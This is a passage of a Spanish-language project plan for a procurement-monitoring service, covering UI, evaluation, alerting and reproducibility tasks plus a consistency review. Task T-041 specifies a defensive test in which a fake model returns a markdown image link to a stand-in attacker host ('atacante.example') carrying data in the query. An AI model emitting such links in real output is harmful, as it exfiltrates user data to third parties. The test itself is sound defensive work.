  - [ ] Un cliente estándar lista seis herramientas y ejecuta `search_tenders` (FR-23).
  - [ ] Un argumento inválido devuelve un error que nombra el argumento y el formato esperado.
  - [ ] Sin clave o con clave revocada, error de autorización (`TestRequiresKey`); claves con SHA-256 en `api_key`.
  - [ ] Respuestas paginadas y acotadas; límite por clave; mismo tope de gasto.
- **Verificar:** `go test -count=1 ./internal/mcpserver/... && go test -tags integration -count=1 ./internal/mcpserver/...`
- **Fuera de alcance:** OAuth (TD-2).
- **Riesgo → mitigación:** el SDK cambia su API → versión fija y la prueba de integración con su propio cliente.

*Punto de control: US-8 funciona con un cliente MCP estándar.*

---

## M7 — Interfaz, análisis y publicación (ciclo 4, semanas 4-6)

- [ ] T-039 Interfaz de ficha, red, señales y similares (se ejecuta al final del ciclo 3)
- [ ] T-040 Análisis de fallos
- [ ] T-041 Interfaz de consulta estructurada e investigación
- [ ] T-042 Alertas y feed
- [ ] T-043 Ejecución final y reproducibilidad

---
### T-039 · Interfaz: ficha de proveedor, red, señales y contratos similares   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-9, FR-14, FR-15, FR-16 · US-4, US-5 · **Decisión:** ADR-0004 (Q-1)
- **Depende de:** T-030, T-027
- **Leer primero:** docs/prd.md (flujo "Perfilar un proveedor") · docs/open-questions.md Q-1
- **Tocar solo:** web/src/pages/Supplier.tsx, web/src/pages/Buyer.tsx, web/src/components/Network.tsx, web/src/components/SimilarContracts.tsx, web/src/api.ts, web/src/i18n/es.ts, web/e2e/supplier.spec.ts, internal/platform/config.go, internal/httpapi/suppliers.go, .env.example
- **NO tocar:** internal/graph/**, internal/search/**
- **Hecho cuando:**
  - [ ] Ficha con contratos, entidades, valor total y representantes; red a dos saltos como listas agrupadas por tipo de arista, cada arista con enlaces a sus registros; señales de la entidad con definición y evidencia; cada contrato con "ver similares".
  - [ ] `RADAR_SHOW_REP_NAMES` (por defecto `false` en `demo` mientras Q-1 siga abierta): con `false`, la API y la interfaz muestran `rep:<token>`.
  - [ ] `supplier.spec.ts` abre una ficha de la muestra y una arista; axe sin violaciones serias ni críticas.
- **Verificar:** `go test -count=1 ./internal/httpapi/ -run TestSupplier && docker compose -f deploy/compose.yaml up -d --wait --build && pnpm --dir web exec playwright test e2e/supplier.spec.ts`
- **Fuera de alcance:** visualización de grafo con física o arrastre.
- **Riesgo → mitigación:** red ilegible con muchos nodos → listas por tipo, máximo 50 por salto, indicación de `truncated`.

---
### T-040 · Análisis de fallos publicado   tamaño:M  riesgo:BAJO  *medición*
- **Implementa:** FR-24; mide A-10 · R-6
- **Depende de:** T-037
- **Leer primero:** docs/evaluation-plan.md §7 · eval/results/failure-notes-match-dev.md
- **Tocar solo:** eval/radar_eval/failures.py, eval/tests/test_failures.py, eval/results/failure-analysis.md
- **NO tocar:** eval/datasets/**, internal/**
- **Interfaces:**
  - *Produce:* `python -m radar_eval.failures --dataset <d> --split test --max 60` (muestra los fallos y escribe la plantilla)
- **Hecho cuando:**
  - [ ] Hasta 60 fallos por conjunto con causa asignada según evaluation-plan.md §7; tabla de frecuencias y ejemplos (solo procesos y contratos con persona jurídica).
  - [ ] Veredicto de A-10 con la cifra (`A-10: verdadero|falso`).
- **Verificar:** `uv run --project eval pytest eval/tests/test_failures.py -q && grep -q 'A-10:' eval/results/failure-analysis.md`
- **Fuera de alcance:** cambiar el sistema por lo encontrado (cada cambio es una tarea nueva y una variante nueva).
- **Riesgo → mitigación:** ninguno relevante.

---
### T-041 · Interfaz: consulta estructurada e investigación con traza   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-17, FR-19, FR-20 · US-6, US-7
- **Depende de:** T-035
- **Leer primero:** docs/prd.md (flujo "Preguntar") · docs/security-baseline.md TH-21, AB-12
- **Tocar solo:** web/src/pages/Ask.tsx, web/src/pages/Investigation.tsx, web/src/api.ts, web/src/i18n/es.ts, web/e2e/ask.spec.ts, web/e2e/investigation.spec.ts
- **NO tocar:** internal/**
- **Hecho cuando:**
  - [ ] La consulta estructurada muestra la consulta ejecutada, la tabla, el número de filas, `truncated` y la fecha de los datos.
  - [ ] La investigación muestra afirmaciones con citas como enlaces internos, la traza paso a paso con tokens, costo y duración, y los avisos de límite y de lenguaje.
  - [ ] `investigation.spec.ts` (AB-12): con el cliente de modelo falso que devuelve `![x](https://atacante.example/?d=1)`, el texto aparece literal y no hay peticiones a otro origen.
  - [ ] Aviso de no escribir datos personales en las preguntas; con el tope agotado, el mensaje de `BUDGET_EXHAUSTED`.
- **Verificar:** `docker compose -f deploy/compose.yaml up -d --wait --build && pnpm --dir web exec playwright test e2e/ask.spec.ts e2e/investigation.spec.ts`
- **Fuera de alcance:** respuesta en flujo continuo (las investigaciones duran ≤ 30 s; se muestra un estado de espera).
- **Riesgo → mitigación:** el cliente falso no está disponible en compose → `RADAR_LLM_PROVIDER=fake` solo se acepta con `RADAR_DEPLOYMENT=lab`.

---
### T-042 · Alertas y feed Atom   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-12 · US-3
- **Depende de:** T-021
- **Leer primero:** docs/architecture.md §6 (idempotencia de alertas) · docs/security-baseline.md TH-13
- **Tocar solo:** internal/match/alerts.go, internal/match/alerts_integration_test.go, internal/httpapi/feed.go, internal/httpapi/feed_test.go, api/openapi.yaml, cmd/radar/main.go, web/src/pages/Matches.tsx, .github/workflows/ingest-demo.yml
- **NO tocar:** internal/search/**
- **Interfaces:**
  - *Produce:* `(*match.Service).GenerateAlerts(ctx context.Context) (int, error)` · subcomando `radar alerts` · `GET /v1/profiles/{id}/alerts.atom?token=`
- **Hecho cuando:**
  - [ ] Tras una actualización diaria exitosa, cada proceso abierto nuevo que coincide con un perfil se registra una sola vez por `(profile_id, tender_id)`; dos ejecuciones con dos procesos nuevos dejan dos alertas.
  - [ ] Feed Atom válido con título, entidad, cierre, razones y enlace oficial; token incorrecto → 404; el token no aparece en registros.
  - [ ] La página de coincidencias muestra el enlace del feed; `ingest-demo.yml` ejecuta `radar alerts` tras la ingesta.
- **Verificar:** `go test -tags integration -count=1 ./internal/match/ -run TestGenerateAlerts && go test -count=1 ./internal/httpapi/ -run TestFeed`
- **Fuera de alcance:** correo o mensajería (futuro del PRD).
- **Riesgo → mitigación:** alertas tras una ingesta fallida → `alerts` no corre si la última ejecución está `failed` (T-016).

---
### T-043 · Ejecución final, tabla en el README y comprobación de reproducibilidad   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-24, FR-26 · US-9 · SM-C3
- **Depende de:** T-040, T-041
- **Leer primero:** docs/evaluation-plan.md §6 y §8 · docs/adr/ADR-0007-evaluacion-por-api-con-instantanea.md
- **Tocar solo:** eval/radar_eval/reproduce.py, eval/tests/test_reproduce.py, .github/workflows/release.yml, .github/workflows/ci.yml, README.md, eval/results/results.md, eval/results/runs.jsonl, docs/blueprint.md
- **NO tocar:** eval/datasets/**, internal/**
- **Interfaces:**
  - *Produce:* `python -m radar_eval.reproduce --row <conjunto>/<variante> --tolerance <x>`
- **Hecho cuando:**
  - [ ] `reproduce` restaura la instantánea de la fila, levanta el servicio con `RADAR_SNAPSHOT`, mide y compara con `results.json`.
  - [ ] Trabajo `fresh-clone` en CI (manual): clona en un ejecutor limpio, `docker compose up`, prueba de humo y `reproduce --row match/fts --tolerance 0.005`.
  - [ ] `release.yml` genera el SBOM con `syft` y lo adjunta al lanzamiento junto con la tabla.
  - [ ] Tabla final en el README; las ejecuciones de prueba restantes, si se usan, con motivo en `runs.jsonl`; estado del blueprint actualizado.
- **Verificar:** `uv run --project eval pytest eval/tests/test_reproduce.py -q && uv run --project eval python -m radar_eval.reproduce --row match/fts --tolerance 0.005`
- **Fuera de alcance:** nuevas variantes.
- **Riesgo → mitigación:** la instantánea publicada no coincide → el hash de `snapshots.lock` lo detecta antes de medir.

*Punto de control: US-9 comprobada en una máquina limpia.*

---

## Definición de terminado

**Código completo**
- [ ] Implementado según los criterios de aceptación del PRD que cita la tarea y su lista "Hecho cuando".
- [ ] Pruebas según [testing-strategy.md](../testing-strategy.md) para la criticidad del componente, con los casos de abuso que la tarea nombra.
- [ ] L1 y L2 sin errores; L3 en verde si la tarea toca base, API o contenedor.

**Verificado**
- [ ] "Verificar" ejecutado de nuevo al final, con la salida completa y el código de salida leídos.
- [ ] La salida está pegada en el commit o en la PR; nunca "debería pasar".

**Revisado**
- [ ] Revisión en frío del diff contra el bloque de la tarea (al día siguiente o tras una pausa): cada punto de "Hecho cuando" implementado, los casos de borde con prueba, nada fuera de "Tocar solo".
- [ ] Lista de revisión de [quality-baseline.md §1](../quality-baseline.md) recorrida, incluida la parte de seguridad.
- [ ] CI en verde en la PR.

**Documentado**
- [ ] `api/openapi.yaml` al día si cambió la API; `.env.example` al día si hay variables nuevas.
- [ ] Mediciones en `docs/measurements/` o `eval/results/` con fecha cuando la tarea es de medición.
- [ ] Supuestos falsados o preguntas nuevas anotados en [open-questions.md](../open-questions.md).

**Listo para desplegar**
- [ ] Migraciones solo hacia adelante y compatibles con la versión anterior del código.
- [ ] Métricas y registros nuevos sin datos personales.

---

## Comprobación de consistencia (2026-11-20)

Pasada de solo lectura sobre prd.md, architecture.md, data-sources.md, los ADR y este plan.

### Hallazgos

| ID | Categoría | Severidad | Ubicación | Resumen | Resolución |
|---|---|---|---|---|---|
| F-1 | Inconsistencia | MEDIA | architecture.md §13; PRD SM-2 | Reordenar con 512 dimensiones da 1.152 bytes por texto y excede los 640 de SM-2 | ADR-0003: la opción C se publica como SM-2 no cumplido con 640 bytes; el objetivo no se reescribe |
| F-2 | Cobertura | MEDIA | architecture.md §7 (valores de `variant`) | Faltan `baseline` (necesaria para medir SM-1 por la API según AD-2) y las variantes de laboratorio `dense_bin_only`, `dense_half_hnsw` | Añadidas en T-011, T-021 y evaluation-plan.md §4; actualizar architecture.md §7 en una tarea de documentación al cerrar M3 |
| F-3 | Inconsistencia | MEDIA | data-sources.md §4 (HMAC de representante con "tipo ‖ número") y §3 (tipo de documento del representante prohibido) | El tipo no se descarga, así que no puede entrar en el HMAC | ADR-0004: etiqueta fija `"rep"` |
| F-4 | Inconsistencia | BAJA | data-sources.md §6, obligación 3 | Citaba FR-15 para la redacción neutra de señales; corresponde a FR-16 | Corregido |
| F-5 | Cobertura | MEDIA | architecture.md §5 y §6 | Este plan añade la tabla `suppression`, la columna `tender.awarded_supplier_id` y el paquete `internal/snapshot`, que no están en el modelo ni en la tabla de módulos | Definidos en ADR-0004, ADR-0007, T-013, T-015 y T-019; actualizar architecture.md junto con F-2 |
| F-6 | Inconsistencia | MEDIA | architecture.md §9 (modelo de lenguaje) | Lista la capa gratuita de Gemini como opción; sus términos permiten revisión humana y piden no enviar datos personales | security-baseline.md TH-06 la excluye en la instancia pública; Q-4 |
| F-7 | Ambigüedad | BAJA | architecture.md §9 (Neon) | Dice "100 horas de cómputo"; la página de precios dice 100 CU-hora por proyecto (verificado 2026-11-20) | Sin cambio funcional; corregir la redacción con F-2 |
| F-8 | Inconsistencia | BAJA | architecture.md §12, data-sources.md §8 frente a A-10 (T-040) | Hablan del análisis de fallos del ciclo 2, pero A-10 se comprueba en T-040 (ciclo 4) | T-026 produce el recuento preliminar en desarrollo; T-040 publica el veredicto |
| F-9 | Ambigüedad | BAJA | architecture.md §9 (embeddings) | El enlace de la ficha apunta a la de 8B, aunque la cifra citada es la de 0.6B (la ficha de 8B trae la tabla comparativa) | Sin cambio |
| F-10 | Tamaño | MEDIA | Este plan | 22 tareas son de tamaño L o manuales; los ID citados en prd.md y architecture.md (T-008 a T-015, T-025, T-027, T-034, T-037, T-038, T-040) impiden partirlas sin renumerar | Se permiten dos sesiones con commit intermedio en verde; la estimación total es ~196 h, dentro del apetito |
| F-11 | Riesgo de plan | MEDIA | Ciclo 1 | ~59 h estimadas para 48-60 h disponibles | Si M1 no cierra en la semana 4, la página de estado de T-016 pasa al ciclo 2 (el detector de FR-5 se queda) |

Sin hallazgos CRÍTICOS ni ALTOS. Ninguna tarea contradice un ADR aceptado ni construye un no-objetivo (no hay cuentas, pagos, correo, SECOP I, pliegos, personas naturales ni puntaje de riesgo).

### Cobertura

FR-1 → T-003, T-004, T-009, T-014, T-028 · FR-2 → T-004, T-013, T-014, T-028 · FR-3 → T-013, T-014, T-028 · FR-4 → T-006, T-016 · FR-5 → T-016 · FR-6 → T-005, T-006 · FR-7 → T-006, T-022 · FR-8 → T-005, T-011, T-018, T-021, T-026 · FR-9 → T-027, T-039 · FR-10 → T-020, T-022 · FR-11 → T-021, T-022 · FR-12 → T-042 · FR-13 → T-020, T-022 · FR-14 → T-029, T-039 · FR-15 → T-029, T-039 · FR-16 → T-030, T-039 · FR-17 → T-032, T-041 · FR-18 → T-031, T-032 · FR-19 → T-035, T-041 · FR-20 → T-035, T-041 · FR-21 → T-017, T-032, T-035 · FR-22 → T-017 · FR-23 → T-038 · FR-24 → T-012, T-025, T-026, T-040, T-043 · FR-25 → T-012, T-023, T-024, T-033, T-036 · FR-26 → T-001, T-007, T-008, T-015, T-043 · FR-27 → T-016, T-019

Supuestos con tarea que los mide: A-2, A-3 → T-010 · A-4 → T-008 · A-5, A-6 → T-009 · A-7 → T-014 · A-8 → T-013 · A-9 → T-015 · A-10 → T-040 · A-12 → T-001, T-011, T-038 · A-13 → T-034, T-037 · A-1 y A-11 se comprueban fuera del código (conversaciones tras el ciclo 2; Q-1).

Entidades del modelo de datos y tarea que las crea: `ingest_run`, `buyer`, `tender` → T-002 · `indexed_text`, `document_text` → T-005 (vectores en T-011) · `supplier` → T-013 · `contract`, `legal_rep`, `supplier_rep` → T-014 · `daily_spend` → T-017 · `suppression` → T-019 · `profile`, `alert`, `idempotency_key` → T-020 · `bid` → T-028 · `edge`, `signal` → T-029 · `sql_query_log` → T-032 · `investigation` → T-035 · `api_key` → T-038.

Contrato de la API: `TestOpenAPIConformance` (T-006) y cada tarea que añade un endpoint actualiza `api/openapi.yaml` y valida sus respuestas contra él.

### Métricas

Requisitos 27 · Tareas 43 · Cobertura de requisitos 100 % · Ambigüedades 2 (F-7, F-9) · Duplicaciones 0 · Críticos 0 · Altos 0
